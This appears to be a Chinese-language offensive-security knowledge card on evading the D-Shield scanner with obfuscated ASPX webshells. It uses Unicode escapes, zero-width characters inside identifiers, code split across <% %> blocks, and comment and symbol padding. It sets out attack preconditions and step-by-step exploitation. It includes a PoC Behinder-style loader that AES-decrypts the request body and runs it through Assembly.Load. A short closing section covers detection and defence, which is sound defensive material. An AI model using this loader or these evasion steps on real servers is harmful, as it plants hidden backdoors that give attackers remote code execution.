---
id: web-dotnet-aspx-source-syntax-obfuscation-dshield-evasion
title: ASPX 源文件语法混淆绕过 D盾查杀：Unicode 转义、零宽字符拆标识符、<% %> 分段与注释/花括号/分号填充
type: scenario
domain: web
path: web/dotnet
technique: aspx-source-syntax-obfuscation-av-evasion
aliases:
- aspx 源文件免杀
- aspx unicode 编码免杀
- 零宽字符 aspx 免杀
- D盾 aspx 免杀
- <% %> 拆分免杀
- aspx 注释填充免杀
- 冰蝎 aspx 语法混淆
tags:
- web
- dotnet
- aspnet
- iis
- webshell
- av-evasion
- obfuscation
- unicode
- zero-width
- dshield
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V795
  verified_at: '2026-11-15T01:49:28+08:00'
  notes: 已对照原文与全部10张图核对；修正正文中U转义的双反斜杠笔误（\U→\U）；原文仅展示D盾静态扫描0可疑，未展示客户端连接与运行时执行，卡内已注明此未验证点
---

## 一句话结论

ASP.NET 在编译 aspx 之前先由语言词法分析器处理源码，而 D盾一类静态查杀只看磁盘上的原始文本；把冰蝎/哥斯拉 aspx 里的类型名、方法名、关键字用 `\uXXXX`/`\UXXXXXXXX` 转义，在标识符内部插入零宽/格式控制字符，用多个 `<% %>` 块把语句拆开，再插入 `/* */`、`///`、`@`、`{}`、`;` 等冗余，源码中的敏感特征就变成不连续片段，D盾扫描报告 0 可疑，而语义保持不变。

## 原理

- 查杀面在源文本：D盾等工具按正则/关键字匹配 aspx 文件（`eval`、`Request`、`Assembly.Load`、`RijndaelManaged` 等），不实现 C#/JScript 词法分析。合法但非连续的写法不会被它还原成完整 token，特征因此丢失。
- 执行面在编译器：ASP.NET 首次请求时把页面上所有 `<% %>` 代码块按出现顺序拼接成一个渲染方法（如 `__Render_*`），再交给 C# 或 JScript 编译器。所以一条语句可以跨多个代码块书写，块间还能夹 HTML 文本、注释和换行，编译器只看到最终 token 流。
- Unicode 转义：C# 标识符允许 `\uXXXX`（4 位十六进制）和 `\UXXXXXXXX`（8 位）两种转义，`\U00000052` 就是 `R`；JScript 只接受 `\uXXXX`，不支持 8 位/补零写法。
- 零宽与格式字符：标识符内部允许 Unicode 类别 Cf 的格式控制字符，编译时被忽略。原文列举 ZWNJ `\u200c`、ZWJ `\u200d`、LRM `\u200e`、RLM `\u200f`、ZWNBSP `\ufeff`、LRE/RLE/PDF/LRO/RLO `\u202a`–`\u202e`；插入位置必须在标识符内部，放在 token 边界或字面量里会报语法错误。
- `@` 逐字标识符：C# 中 `@Load` 与 `Load` 是同一个标识符，可在类型名、方法名前任意添加，用来拆开连续关键字。
- 注释与换行：`/*...*/` 可插在 token 之间；`///` 是 C# 的 XML 文档注释，注释到行尾，配合换行能把一条语句拆进多行，行首填充的 `///...` 内容全部被编译器忽略。
- 冗余符号：语句结束后追加大量 `;`、代码块中插入多余 `{}` 不改变语义。
- 指令变体：`<%@ Page Language="csharp"%>`、`<%@Page Language=JS%>`、`<% @language="Csharp" %>` 等写法等价，指令不一定要放页面最前面；`<script language=csharp runat=server>` 是另一种等价声明块。
- 边界：以上只作用于源文件文本层。ASP.NET 动态编译产物（`Temporary ASP.NET Files` 下的 DLL）仍包含真实的敏感方法调用与字符串常量，如果杀软扫描编译产物，需要另做反射/字符串编码处理（见关联卡）。

## 触发条件

- 攻击者能把可控 aspx 内容写入 Web 目录并被 IIS/ASP.NET 解析（上传点、任意文件写、文件包含等均可）。
- 目标主机或上传链路使用基于源码文本特征的 webshell 查杀（D盾等），直接上传特征明显的冰蝎/哥斯拉马会被拦截。
- 目标 ASP.NET 的语言与解析器支持所用写法：C# 支持 `\\U` 8 位补零，JScript 只支持 `\u` 4 位。
- 服务端扫描的是源文件；若同时扫描动态编译产物，本手法只解决第一层。

## 利用步骤

1. 选定一个 aspx 加密马（冰蝎/哥斯拉），把其中的类型名、方法名、关键字（`Assembly`、`Load`、`Session`、`Add`、`Encoding`、`GetBytes`、`Request`、`BinaryRead`、`ContentLength`、`RijndaelManaged` 等）逐个转成 Unicode 转义。
2. 在标识符内部插入零宽/格式控制字符（如 `Request.C\u202con\u202dtent\u202bLen\u202egth`），每改一处都验证不改变语义。
3. 把长语句按 token 边界拆进多个 `<% %>` 块，块间可以只放一个 token 或一段注释。
4. 在 token 之间插入 `/*噪音*/`；用 `///...` 加换行让语句续到下一行；在类型名/方法名前加 `@`。
5. 在语句尾部追加大量 `;` 与 `{}`；把 Page 指令改写成等价变体并移到后面。
6. 上传/落盘后用 D盾扫描确认 0 可疑；访问页面确认能通过编译。原文只展示了静态扫描结果，没有展示客户端连接和加密马执行。

## PoC

最小示意（组合各类变换，省略冰蝎载荷细节）：

```aspx
<%@ Page Language="C#"%>
<%
@
Session/*x*/
.
@
Add("k","e45e329feb5d925b");
byte[] k = Encoding.Default.GetBytes(Session[0] + "");
byte[] c = Request.BinaryRead(Request.C\u202con\u202dtent\u202bLen\u202egth);
Assembly./*x*/@Load(new System.Security.Cryptography.RijndaelManaged().CreateDecryptor(k,k).TransformFinalBlock(c,0,c.Length)).CreateInstance("U").Equals(this);
{{{;}}}
%>
<% @language="CSHARP" %>
```

原文最终形态在此基础上把类名/方法名进一步用 `\\U000000XX` 全量转义、按 token 拆成十余个 `<% %>` 块，并插入 `//////@#@!#...` 行注释；D盾对文件/目录扫描报告「检测文件数 6～13，发现可疑文件 0」。

## 变体与关联

- 变体：JScript 语言块（`<%@ Page Language="Jscript"%>`）只支持 `\uXXXX`，只能小 u 逐字符转义，连 `eval` 也要写成 `\u0065\u0076\u0061\u006C`。
- 变体：用 `<script language=csharp runat=server>` 块替代 `<% %>` 块承载混淆后的代码。
- 关联：[[web-dotnet-aspnet-webshell-compiled-assembly-evasion]]——同族手法的另一半：源码层混淆对动态编译产物无效，那张卡用反射 + 变异 base64 处理 `Temporary ASP.NET Files` DLL 的查杀；本卡只覆盖源文件静态扫描层，两卡互补。
- 关联：[[web-generic-file-upload-waf-junk-padding-aspx-content-bypass]]——另一类内容检测绕过（垃圾填充改变检测窗口），可与本卡的语言级拆分叠加。
- 边界：不同 ASP.NET/编译器版本对个别转义写法的接受度不同（尤其 `\\U` 8 位补零），需按目标实测。

## 检测与防御

- 检测：对 aspx 源码先规范化再匹配——解码 `\uXXXX`/`\UXXXXXXXX` 转义、删除零宽与 Cf 格式控制字符、拼接全部 `<% %>` 块、剥离注释后再做 webshell 特征匹配；语言感知的 AST 解析比正则可靠。
- 检测：关注含大量 Unicode 转义、零宽字符、`@` 逐字标识符前缀、`///` 行注释、`{;;;;}` 冗余的 aspx；监控 Web 目录新增脚本和首次访问触发的动态编译。
- 防御：Web 目录只读或禁止上传脚本扩展名；IIS 按白名单配置处理程序；上传内容解码后再做深度检查；开启 AMSI/EDR 并扫描 `Temporary ASP.NET Files`；多引擎交叉扫描。
